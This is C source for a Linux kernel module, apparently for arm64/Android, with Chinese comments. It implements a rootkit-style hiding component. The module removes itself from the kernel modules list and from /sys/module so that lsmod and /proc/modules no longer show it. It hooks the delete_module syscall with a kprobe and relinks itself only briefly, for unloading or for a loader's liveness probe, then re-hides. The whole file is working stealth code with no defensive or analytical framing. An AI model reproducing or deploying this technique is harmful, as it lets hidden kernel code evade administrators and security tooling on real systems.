#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/mutex.h>
#include <linux/kprobes.h>
#include <linux/uaccess.h>
#include <linux/rcupdate.h>
#include <linux/string.h>
#include <linux/workqueue.h>
#include <linux/jiffies.h>
#include <linux/fcntl.h>
#include <linux/version.h>
#include <generated/uapi/linux/version.h>
#include "sym.h"
#include "modhide.h"
#include "hookch.h"

static int modhide = QM_MODHIDE_FULL;
module_param(modhide, int, 0644);
MODULE_PARM_DESC(modhide, "0=off 1=list 2=list+sysfs (默认 2)");
typedef void (*QM_kobject_del_fn)(struct kobject *kobj);
typedef int  (*QM_kobject_add_fn)(struct kobject *kobj,
				    struct kobject *parent, const char *fmt, ...);
static QM_kobject_del_fn g_kobject_del;
static QM_kobject_add_fn g_kobject_add;
static DEFINE_MUTEX(g_modhide_lock);
static bool g_list_hidden;
static bool g_sysfs_hidden;
static struct kobject *g_saved_parent;
static struct kset    *g_saved_kset;
/*
 * 刷入器探活用：模块隐藏后也要能让刷入器知道它已经加载，否则第二次
 * 刷入会再 init_module 一份同名内核模块（重复 hook → 重启）。
 *
 * 探活方式是传无效 flags 调 delete_module：下面的 rmmod 兜底会把 module
 * 链表临时挂回去，内核随即因 flags 非法返回 EINVAL，模块并不会被卸载。
 * 这里过一小段时间自动重新摘链，保证“保留现有模块”时仍然隐藏。
 */
#define QM_PROBE_REHIDE_MS 1500
static void modhide_rehide_work(struct work_struct *work);
static DECLARE_DELAYED_WORK(g_rehide_work, modhide_rehide_work);
/*
 * modules 链表头缓存。摘链前必须能解析到它，否则 restore 会失败，
 * 而 free_module() 会对一个没人挂过的 list 节点做 list_del → 写 LIST_POISON → panic。
 */
static struct list_head *g_modules_head;

static bool modhide_kptr(const void *p)
{
	unsigned long v = (unsigned long)p;
	return v >= 0xffff000000000000UL;
}
static struct list_head *modhide_modules_head(void)
{
	unsigned long a = QM_kallsyms_lookup_name("modules");
	if (!a || a == (unsigned long)-1)
		return NULL;
	return (struct list_head *)a;
}
static void modhide_rehide_work(struct work_struct *work)
{
	struct list_head *next, *prev;
	bool rehidden = false;

	(void)work;
	if (READ_ONCE(g_list_hidden))
		return;
	mutex_lock(&g_modhide_lock);
	if (!g_list_hidden) {
		next = THIS_MODULE->list.next;
		prev = THIS_MODULE->list.prev;
		if (!modhide_kptr(next) || !modhide_kptr(prev) ||
		    next == &THIS_MODULE->list ||
		    prev == &THIS_MODULE->list) {
			mutex_unlock(&g_modhide_lock);
			pr_warn("[QM-modhide] 重新隐藏时链表状态异常, 跳过\n");
			return;
		}
		list_del_rcu(&THIS_MODULE->list);
		WRITE_ONCE(g_list_hidden, true);
		rehidden = true;
	}
	mutex_unlock(&g_modhide_lock);
	if (!rehidden)
		return;
	synchronize_rcu();
	pr_info("[QM-modhide] 探活窗口结束, module 链表已重新隐藏\n");
}
int QM_modhide_state(void)
{
	if (g_list_hidden && g_sysfs_hidden)
		return QM_MODHIDE_FULL;
	if (g_list_hidden)
		return QM_MODHIDE_LIST;
	if (g_sysfs_hidden)
		return QM_MODHIDE_LIST;
	return QM_MODHIDE_OFF;
}

int QM_modhide_list_hidden(void)
{
	return READ_ONCE(g_list_hidden) ? 1 : 0;
}

/* ---------------- rmmod 兜底 ----------------
 * 模块把自己从 modules 链表摘掉之后，delete_module() 的 find_module(name)
 * 按名字查不到 → rmmod 直接报 “module not found”(ENODEV)，而且此时
 * OP_MODULE_SHOW 也没通道可用 → 模块永远下不掉，只能重启。
 *
 * 这里在 delete_module 入口看一眼名字：是我们就先把链表项挂回去，
 * 让这次 rmmod 正常找到模块并走可卸载流程。
 * kprobe 上下文不能睡眠，所以用 __copy_from_user_inatomic 读名字。
 */
static struct kprobe g_rmmod_kp;
static bool g_rmmod_kp_on;

static int modhide_rmmod_check(const char __user *uname, unsigned int flags)
{
	/* 模块名最长 64 字节（MODULE_NAME_LEN 在不同版本里有不同定义，这里用字面量） */
	char name[64];
	bool matched = false;

	memset(name, 0, sizeof(name));
	if (!(uname && __copy_from_user_inatomic(name, uname, sizeof(name) - 1))) {
		if (name[0] && !strncmp(name, THIS_MODULE->name, sizeof(name) - 1))
			matched = true;
	} else {
		/* 名字读不到就按“可能是我”处理：宁可短暂暴露，也别让 rmmod 卡死 */
		matched = true;
	}
	if (!matched)
		return 0;
	if (flags & ~(unsigned int)(O_NONBLOCK | O_TRUNC)) {
		if (!READ_ONCE(g_list_hidden))
			return 0;
		/*
		 * 无效 flags 只可能是刷入器探活：链表现在已经（或即将）
		 * 被 QM_modhide_try_restore() 挂回去，内核会在校验 flags
		 * 时返回 EINVAL，模块不会被卸载。窗口结束后自动隐藏。
		 */
		pr_info("[QM-modhide] 检测到探活请求(flags=0x%x), 临时恢复 module 链表\n",
			flags);
		if (QM_modhide_try_restore() == 0)
			schedule_delayed_work(&g_rehide_work,
					      msecs_to_jiffies(QM_PROBE_REHIDE_MS));
		return 0;
	}
	/*
	 * 真正卸载前：
	 *  1. 暂停新的 task_work 入队，并取消还没执行的队列项，释放它们
	 *     持有的模块引用；否则内核 try_stop_module() 会以 EWOULDBLOCK
	 *     拒绝卸载，表现为刷入器一直卡在“卸载失败”。
	 *  2. 模块隐藏时把链表项挂回去，让 find_module(name) 能找到。
	 * 正在执行的回调只能等它自然结束，刷入器会稍后重试。
	 */
	QM_tw_quiesce_for_rmmod();
	if (READ_ONCE(g_list_hidden)) {
		pr_info("[QM-modhide] 检测到 rmmod, 恢复 module 链表以便正常卸载\n");
		QM_modhide_try_restore();
	}
	return 0;
}

/* 系统调用 wrapper：regs[0] 是 pt_regs 指针，名字在 pt_regs->regs[0] */
static int modhide_rmmod_pre_ptregs(struct kprobe *p, struct pt_regs *regs)
{
	struct pt_regs *uregs = (struct pt_regs *)regs->regs[0];

	(void)p;
	if (!uregs || !modhide_kptr(uregs))
		return 0;
	return modhide_rmmod_check((const char __user *)uregs->regs[0],
				   (unsigned int)uregs->regs[1]);
}

/* 内核内部实现：regs[0] 直接就是 module name 用户指针 */
static int modhide_rmmod_pre_direct(struct kprobe *p, struct pt_regs *regs)
{
	(void)p;
	return modhide_rmmod_check((const char __user *)regs->regs[0],
				   (unsigned int)regs->regs[1]);
}

static const struct {
	const char *name;
	int (*pre)(struct kprobe *, struct pt_regs *);
} g_rmmod_syms[] = {
	{ "__arm64_sys_delete_module.cfi_jt", modhide_rmmod_pre_ptregs },
	{ "__arm64_sys_delete_module", modhide_rmmod_pre_ptregs },
	{ "__se_sys_delete_module", modhide_rmmod_pre_direct },
	{ "sys_delete_module", modhide_rmmod_pre_direct },
};

int QM_modhide_watch_rmmod(void)
{
	int i;

	if (g_rmmod_kp_on)
		return 0;
	for (i = 0; i < (int)ARRAY_SIZE(g_rmmod_syms); i++) {
		memset(&g_rmmod_kp, 0, sizeof(g_rmmod_kp));
		g_rmmod_kp.symbol_name = g_rmmod_syms[i].name;
		g_rmmod_kp.pre_handler = g_rmmod_syms[i].pre;
		if (QM_register_kprobe(&g_rmmod_kp) == 0) {
			g_rmmod_kp_on = true;
			pr_info("[QM-modhide] rmmod 兜底已挂: %s\n",
				g_rmmod_syms[i].name);
			return 0;
		}
	}
	pr_warn("[QM-modhide] rmmod 兜底挂不上, 摘链后 rmmod 可能报 not found\n");
	return -ENOENT;
}

static void modhide_rmmod_unwatch(void)
{
	if (g_rmmod_kp_on) {
		QM_unregister_kprobe(&g_rmmod_kp);
		g_rmmod_kp_on = false;
	}
}

/* ---------------- 摘除 / 恢复 ---------------- */

int QM_modhide_init(void)
{
	struct list_head *next, *prev;
	int mode = modhide;

	if (mode <= QM_MODHIDE_OFF)
		return 0;
	mutex_lock(&g_modhide_lock);
	if (g_list_hidden || g_sysfs_hidden) {
		mutex_unlock(&g_modhide_lock);
		return 0;
	}
	/*
	 * 链表一旦摘掉就只能靠 delete_module 入口的 kprobe 找回来；
	 * 这个兜底没挂上时绝不能隐藏，否则 rmmod 永远报 module not found。
	 */
	if (!g_rmmod_kp_on) {
		mutex_unlock(&g_modhide_lock);
		pr_err("[QM-modhide] rmmod 兜底未就绪, 拒绝隐藏 module 链表\n");
		return -EOPNOTSUPP;
	}
	/*
	 * 摘链前先确认能恢复：解析不到 modules 链表头就放弃隐藏，
	 * 否则卸载时 restore 失败会把模块变成一个无法回收的孤立节点。
	 */
	if (!g_modules_head)
		g_modules_head = modhide_modules_head();
	if (!g_modules_head) {
		mutex_unlock(&g_modhide_lock);
		pr_err("[QM-modhide] 解析不到 modules 链表头, 拒绝隐藏\n");
		return -EOPNOTSUPP;
	}
	if (mode >= QM_MODHIDE_FULL) {
		if (!g_kobject_del)
			g_kobject_del = (QM_kobject_del_fn)
				QM_kallsyms_lookup_name("kobject_del");
		if (!g_kobject_del) {
			pr_warn("[QM-modhide] kobject_del 未解析到, 跳过 sysfs 隐藏\n");
		} else if (!THIS_MODULE->mkobj.kobj.state_in_sysfs) {
			pr_warn("[QM-modhide] 模块 kobject 不在 sysfs, 跳过\n");
		} else {
			g_saved_parent = THIS_MODULE->mkobj.kobj.parent;
			g_saved_kset   = THIS_MODULE->mkobj.kobj.kset;
			g_kobject_del(&THIS_MODULE->mkobj.kobj);
			g_sysfs_hidden = true;
			pr_info("[QM-modhide] /sys/module/%s 已摘除\n",
				THIS_MODULE->name);
		}
	}
	next = THIS_MODULE->list.next;
	prev = THIS_MODULE->list.prev;
	if (!modhide_kptr(next) || !modhide_kptr(prev) ||
	    next == &THIS_MODULE->list || prev == &THIS_MODULE->list) {
		pr_warn("[QM-modhide] module 链表状态异常, 放弃摘除 "
			"(struct module 布局可能不符)\n");
		mutex_unlock(&g_modhide_lock);
		return -EINVAL;
	}
	/* modules 链表被多处 RCU 遍历，必须用 RCU 版本 */
	list_del_rcu(&THIS_MODULE->list);
	g_list_hidden = true;
	mutex_unlock(&g_modhide_lock);
	synchronize_rcu();
	pr_info("[QM-modhide] module 链表已摘除: /proc/modules / lsmod 均不可见\n");
	return 0;
}

/* 只恢复链表项：不做任何可能睡眠的动作，可从 kprobe 上下文调用 */
static int modhide_list_restore_locked(void)
{
	if (!g_list_hidden)
		return 0;
	if (!g_modules_head)
		g_modules_head = modhide_modules_head();
	if (!g_modules_head) {
		pr_err("[QM-modhide] 恢复失败: 找不到 modules 链表头\n");
		return -ENOENT;
	}
	list_add_rcu(&THIS_MODULE->list, g_modules_head);
	g_list_hidden = false;
	pr_info("[QM-modhide] module 链表已恢复\n");
	return 0;
}

/* 调用方必须已持有 g_modhide_lock；kobject_add 可能睡眠，故只在正常上下文调用 */
static int modhide_restore_locked(void)
{
	int ret = 0;

	if (!g_list_hidden && !g_sysfs_hidden)
		return 0;
	ret = modhide_list_restore_locked();
	if (g_sysfs_hidden) {
		if (!g_kobject_add)
			g_kobject_add = (QM_kobject_add_fn)
				QM_kallsyms_lookup_name("kobject_add");
		if (!g_kobject_add) {
			pr_warn("[QM-modhide] kobject_add 未解析到, /sys/module 无法重建\n");
			ret = ret ? ret : -ENOENT;
		} else {
			if (g_saved_kset)
				THIS_MODULE->mkobj.kobj.kset = g_saved_kset;
			if (g_kobject_add(&THIS_MODULE->mkobj.kobj,
					  g_saved_parent, "%s",
					  THIS_MODULE->name)) {
				pr_warn("[QM-modhide] kobject_add 失败, /sys/module 未重建\n");
				ret = ret ? ret : -EIO;
			} else {
				g_sysfs_hidden = false;
				pr_info("[QM-modhide] /sys/module/%s 已重建\n",
					THIS_MODULE->name);
			}
		}
	}
	return ret;
}

int QM_modhide_restore(void)
{
	int ret;

	cancel_delayed_work_sync(&g_rehide_work);
	mutex_lock(&g_modhide_lock);
	ret = modhide_restore_locked();
	mutex_unlock(&g_modhide_lock);
	return ret;
}

/*
 * kprobe / 原子上下文专用：拿不到锁就跳过（不能在这里睡眠）。
 * 拿不到锁往往说明另一个上下文正在恢复，直接返回 -EBUSY。
 */
int QM_modhide_try_restore(void)
{
	int ret;

	if (!mutex_trylock(&g_modhide_lock))
		return -EBUSY;
	/*
	 * kprobe 上下文不能睡眠：只把链表项挂回去（rmmod 就够了），
	 * sysfs 的 kobject_add 留到 driver_unload 的正常上下文里做。
	 */
	ret = modhide_list_restore_locked();
	mutex_unlock(&g_modhide_lock);
	return ret;
}

void QM_modhide_exit(void)
{
	cancel_delayed_work_sync(&g_rehide_work);
	modhide_rmmod_unwatch();
	mutex_lock(&g_modhide_lock);
	/* 仍然隐藏时不清标志：清了会让 free_module 以为节点还在链表上 */
	if (!g_list_hidden && !g_sysfs_hidden) {
		g_modules_head = NULL;
		g_saved_parent = NULL;
		g_saved_kset = NULL;
	}
	mutex_unlock(&g_modhide_lock);
}
